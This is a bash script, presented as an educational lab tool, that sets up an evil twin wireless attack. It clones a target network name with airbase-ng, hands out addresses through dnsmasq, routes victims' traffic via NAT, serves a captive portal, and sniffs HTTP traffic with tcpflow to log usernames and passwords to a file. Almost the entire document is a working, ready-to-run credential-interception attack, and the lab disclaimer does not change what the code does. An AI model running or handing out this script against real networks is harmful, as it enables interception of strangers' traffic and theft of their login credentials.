#!/bin/bash
###############################################################################
# Script Name: setup-rogue-ap.sh
# Description: Automated Evil Twin Attack Lab Setup
# Author: Preeti Deepak Soni
# Purpose: Educational - Lab Environment Only
# Usage: sudo ./setup-rogue-ap.sh
###############################################################################

# Color codes for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Print banner
echo -e "${BLUE}"
echo "============================================================"
echo "   Wireless Security Assessment - Evil Twin Attack Lab"
echo "   Educational Purpose Only - Authorized Testing"
echo "============================================================"
echo -e "${NC}"

# Check if running as root
if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] This script must be run as root${NC}"
    echo "    Usage: sudo ./setup-rogue-ap.sh"
    exit 1
fi

# Configuration variables
WIRELESS_INTERFACE="wlan0"
MONITOR_INTERFACE="wlan0mon"
INTERNET_INTERFACE="eth0"
TARGET_SSID="wifi-mobile"
CHANNEL="6"
AP_IP="192.168.1.1"
SUBNET="192.168.1.0/24"
NETMASK="255.255.255.0"
DHCP_START="192.168.1.2"
DHCP_END="192.168.1.30"

# Phase 1: Enable Monitor Mode
echo -e "${YELLOW}[*] Phase 1: Enabling Monitor Mode...${NC}"
airmon-ng check kill
airmon-ng start $WIRELESS_INTERFACE
sleep 2

# Verify monitor mode
if iwconfig $MONITOR_INTERFACE 2>/dev/null | grep -q "Mode:Monitor"; then
    echo -e "${GREEN}[+] Monitor mode enabled successfully on $MONITOR_INTERFACE${NC}"
else
    echo -e "${RED}[!] Failed to enable monitor mode${NC}"
    exit 1
fi

# Phase 2: Create Rogue Access Point
echo -e "${YELLOW}[*] Phase 2: Starting Rogue Access Point...${NC}"
echo -e "${BLUE}    SSID: $TARGET_SSID${NC}"
echo -e "${BLUE}    Channel: $CHANNEL${NC}"

# Start airbase-ng in background
airbase-ng -c $CHANNEL --essid "$TARGET_SSID" $MONITOR_INTERFACE &
AIRBASE_PID=$!
sleep 3

# Phase 3: Configure Tap Interface
echo -e "${YELLOW}[*] Phase 3: Configuring Tap Interface (at0)...${NC}"
ifconfig at0 $AP_IP netmask $NETMASK
ifconfig at0 up
sleep 1

# Verify configuration
if ifconfig at0 | grep -q "$AP_IP"; then
    echo -e "${GREEN}[+] Tap interface configured: $AP_IP/$NETMASK${NC}"
else
    echo -e "${RED}[!] Failed to configure tap interface${NC}"
    exit 1
fi

# Phase 4: Set Up Routing
echo -e "${YELLOW}[*] Phase 4: Configuring Routing...${NC}"
route add -net $SUBNET netmask $NETMASK gw $AP_IP 2>/dev/null

# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward
echo -e "${GREEN}[+] IP forwarding enabled${NC}"

# Phase 5: Configure Firewall (iptables)
echo -e "${YELLOW}[*] Phase 5: Configuring Firewall Rules...${NC}"

# Flush existing rules
iptables -F
iptables -t nat -F

# Configure NAT and forwarding
iptables -A FORWARD -i at0 -o $INTERNET_INTERFACE -j ACCEPT
iptables -t nat -A POSTROUTING -o $INTERNET_INTERFACE -j MASQUERADE

echo -e "${GREEN}[+] Firewall rules configured${NC}"

# Phase 6: Start DHCP/DNS Server (dnsmasq)
echo -e "${YELLOW}[*] Phase 6: Starting DHCP/DNS Server...${NC}"

# Create dnsmasq configuration
cat > /tmp/dnsmasq.conf << EOF
interface=at0
dhcp-range=$DHCP_START,$DHCP_END,$NETMASK,12h
dhcp-option=3,$AP_IP
dhcp-option=6,8.8.8.8,8.8.4.4
log-queries
log-dhcp
EOF

# Start dnsmasq
dnsmasq -C /tmp/dnsmasq.conf -d &
DNSMASQ_PID=$!
sleep 2

echo -e "${GREEN}[+] DHCP/DNS server started${NC}"
echo -e "${BLUE}    DHCP Range: $DHCP_START - $DHCP_END${NC}"
echo -e "${BLUE}    DNS Servers: 8.8.8.8, 8.8.4.4${NC}"

# Phase 7: Start Web Server (Captive Portal)
echo -e "${YELLOW}[*] Phase 7: Starting Web Server...${NC}"
service apache2 start
sleep 2

if systemctl is-active --quiet apache2; then
    echo -e "${GREEN}[+] Apache2 web server started${NC}"
    echo -e "${BLUE}    Captive Portal: http://$AP_IP${NC}"
else
    echo -e "${RED}[!] Failed to start Apache2${NC}"
fi

# Phase 8: Start Credential Capture
echo -e "${YELLOW}[*] Phase 8: Starting Traffic Capture...${NC}"
echo -e "${BLUE}    Monitoring HTTP traffic for credentials...${NC}"
echo -e "${BLUE}    Output: /tmp/credentials.log${NC}"

# Start tcpflow in background
tcpflow -i any -g port 80 2>/dev/null | grep --line-buffered "password\|username\|user\|pass" > /tmp/credentials.log &
TCPFLOW_PID=$!

# Final status
echo -e "${GREEN}"
echo "============================================================"
echo "   [+] Rogue Access Point Setup Complete!"
echo "============================================================"
echo "   AP SSID: $TARGET_SSID"
echo "   AP IP: $AP_IP"
echo "   Channel: $CHANNEL"
echo "   Status: Active and Monitoring"
echo ""
echo "   PIDs:"
echo "   - airbase-ng: $AIRBASE_PID"
echo "   - dnsmasq: $DNSMASQ_PID"
echo "   - tcpflow: $TCPFLOW_PID"
echo ""
echo "   Press Ctrl+C to stop and cleanup"
echo "============================================================"
echo -e "${NC}"

# Cleanup function
cleanup() {
    echo -e "\n${YELLOW}[*] Cleaning up...${NC}"
    kill $AIRBASE_PID 2>/dev/null
    kill $DNSMASQ_PID 2>/dev/null
    kill $TCPFLOW_PID 2>/dev/null
    airmon-ng stop $MONITOR_INTERFACE 2>/dev/null
    iptables -F
    iptables -t nat -F
    service apache2 stop
    echo -e "${GREEN}[+] Cleanup complete${NC}"
    exit 0
}

trap cleanup INT TERM

# Keep script running
while true; do
    sleep 1
done
